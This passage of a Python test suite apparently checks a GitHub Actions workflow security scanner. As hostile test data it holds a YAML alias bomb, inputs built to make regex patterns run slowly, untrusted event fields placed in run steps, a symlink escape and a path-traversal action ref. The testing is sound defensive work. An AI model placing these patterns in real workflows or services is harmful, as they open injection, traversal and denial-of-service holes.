    with contextlib.redirect_stdout(out):
        scanner.print_text(rep)
    assert "\x1b" not in out.getvalue()


def test_never_crashes():
    rnd = random.Random(7)
    seeds = [t for _, t, _, _ in CASES] + [t for t, _ in YAML]
    junk = ["\n", "  ", ":", "- ", "${{", "}}", "'", '"', "|", ">", "&a ", "*a", "[", "]", "{", "}", "#", "\t", "\x00", "\u202e", "uses: ", "on: ", "? "]
    for i in range(3000):
        text = rnd.choice(seeds)
        for _ in range(rnd.randint(1, 4)):
            at = rnd.randrange(len(text) + 1)
            text = text[:at] + rnd.choice(junk) + text[at + rnd.randint(0, 3):]
        for kind in ("workflow", "action", "lock"):
            f = scanner.scan_text("f.yml", text, kind)       # must return, whatever the text is
            scanner.summarise([f], "fuzz", "medium", 0)
            assert not any("checks stopped" in g["message"] for g in f.findings), (text, f.findings)  # and no rule may trip over it


def test_hostile_files():
    """Files written to hang the scanner, to hide from it, or to steer its requests."""
    import time
    head = "on: issue_comment\njobs:\n  j:\n    runs-on: x\n    steps:\n      - run: "
    bomb = "a0: &a0 [x, x, x, x, x, x, x, x, x]\n" + "".join(f"a{i}: &a{i} [" + ", ".join([f"*a{i - 1}"] * 9) + "]\n" for i in range(1, 12))
    slow = {  # each of these took minutes, or did not end, before its pattern was fixed
        "spaces in a key": "a" + " " * 90_000 + "b\n",
        "git pull": head + "git pull " * 10_000 + "\n",
        "curl": head + "curl http://x " * 6_000 + "\n",
        "unclosed expressions": head + "${{ " * 24_000 + "\n",
        "expressions": head + "${{ github.event.comment.body }} " * 2_500 + "\n",
        "base64": head + "base64 -d " * 9_000 + "\n",
        "wide list": "a: [" + "x, " * 30_000 + "y]\n" + "b: [\n" + "  x,\n" * 150_000 + "  y]\n",
        "steps": "on: issue_comment\njobs:\n  j:\n    runs-on: x\n    steps:\n" + "      - uses: a/b@v1\n" * 40_000,
        "jobs": "on: issue_comment\njobs:\n" + "".join(f"  j{i}:\n    needs: [{', '.join(f'j{k}' for k in range(max(0, i - 8), i))}]\n    steps:\n"
                                                        "      - run: gh pr checkout 1\n" for i in range(300)),
        "alias bomb": bomb + "on: push\njobs:\n  j:\n    steps:\n      - run: echo\n        env: *a11\n",
    }
    start = time.time()
    for name, text in slow.items():
        assert max(map(len, text.split("\n"))) <= scanner.MAX_LINE, name  # under the limit, so the patterns themselves are what is timed
        f = scan(text)
        assert name != "alias bomb" or [g["rule"] for g in f.findings] == ["parse-error"], f.findings[:3]
    took = time.time() - start
    assert took < 60, f"{took:.0f} s: a pattern is slow again"

    for text in ("a: " + "x" * (scanner.MAX_LINE + 1) + "\n", scanner.OVERSIZE, "#" * (scanner.MAX_FILE + 1)):
        f = scan(text)                                         # too large to read is said, not skipped
        assert [(g["rule"], g["severity"]) for g in f.findings] == [("parse-error", "high")] and f.score == 80, f.findings
    with tempfile.TemporaryDirectory() as tmp:
        root = pathlib.Path(tmp) / "repo"
        (root / ".github/workflows").mkdir(parents=True)
        (root / ".github/workflows/big.yml").write_text("#" * (scanner.MAX_FILE + 1))
        outside = pathlib.Path(tmp) / "secret.yml"
        outside.write_text(wf('- run: echo "${{ github.event.issue.title }}"', "issues"))
        os.symlink(outside, root / ".github/workflows/link.yml")
        with contextlib.redirect_stderr(io.StringIO()) as err:
            files = scanner.scan_local([str(root)])
        assert [(pathlib.Path(f.path).name, f.findings[0]["rule"]) for f in files] == [("big.yml", "parse-error")] and "link.yml" in err.getvalue()
        with contextlib.redirect_stderr(io.StringIO()) as err:
            try:
                scanner.main(["local", str(root / "nowhere")])
                raise AssertionError("a path that does not exist must end the scan")
            except SystemExit as e:
                assert e.code == 2 and "does not exist" in err.getvalue()

    asked, real_http = [], scanner.http    # what a workflow says must stay one piece of the request path

    def http(url):
        asked.append(url)
        return (200, json.dumps({"full_name": "some/action", "default_branch": "main", "owner": {"login": "some"}})) if url.endswith("/repos/some/action") else (404, "")
    scanner.http, scanner._CACHE = http, {}
    try:
        scanner.look_up([scan(wf("- uses: some/action@x/../../../../user?y=1#z"))])
        assert scanner.raw_file("a/b", "v1/../../c/d/main", "action.yml") is None and scanner.raw_file("a/b", "v1", "../../x") is None
    finally:
        scanner.http, scanner._CACHE = real_http, {}
        scanner.NET.update(calls=0, down="")
    assert asked == ["https://api.github.com/repos/some/action",
                     "https://api.github.com/repos/some/action/releases/tags/x%2F..%2F..%2F..%2F..%2Fuser%3Fy%3D1%23z"], asked


def test_corpus():
    root = os.environ.get("CORPUS")
    if not root:
        return "skipped (set CORPUS to a folder of checkouts)"
    try:
        import yaml
    except ImportError:
        yaml = None
    n = same = 0
    for p in sorted(pathlib.Path(root).rglob("*")):
        if not (p.is_file() and scanner.wanted(str(p)) in ("workflow", "action")):
            continue
        text = p.read_text(encoding="utf-8", errors="replace")
        n += 1
        f = scanner.scan_text(str(p), text, scanner.wanted(str(p)))
        if yaml and not any(g["rule"] == "parse-error" for g in f.findings):
            try:
                ref = yaml.load(text, Loader=yaml.BaseLoader)
            except yaml.YAMLError:
                continue
            if "<<" not in text:  # BaseLoader does not apply merge keys
                assert plain(scanner.load(text)) == plain("" if ref is None else ref), f"the YAML reader differs from PyYAML on {p}"
                same += 1
    return f"{n} files scanned" + (f", {same} identical to PyYAML" if yaml else ", PyYAML not installed")


if __name__ == "__main__":
    for name, test in sorted(globals().items()):
        if name.startswith("test_"):
            note = test()
            print(f"ok  {name[5:]}" + (f": {note}" if note else ""))
    print(f"all checks passed ({len(CASES)} rule cases, {len(YAML)} YAML cases, {len(scanner.RULES)} rules, {len(scanner.ADVISORIES)} advisories)")
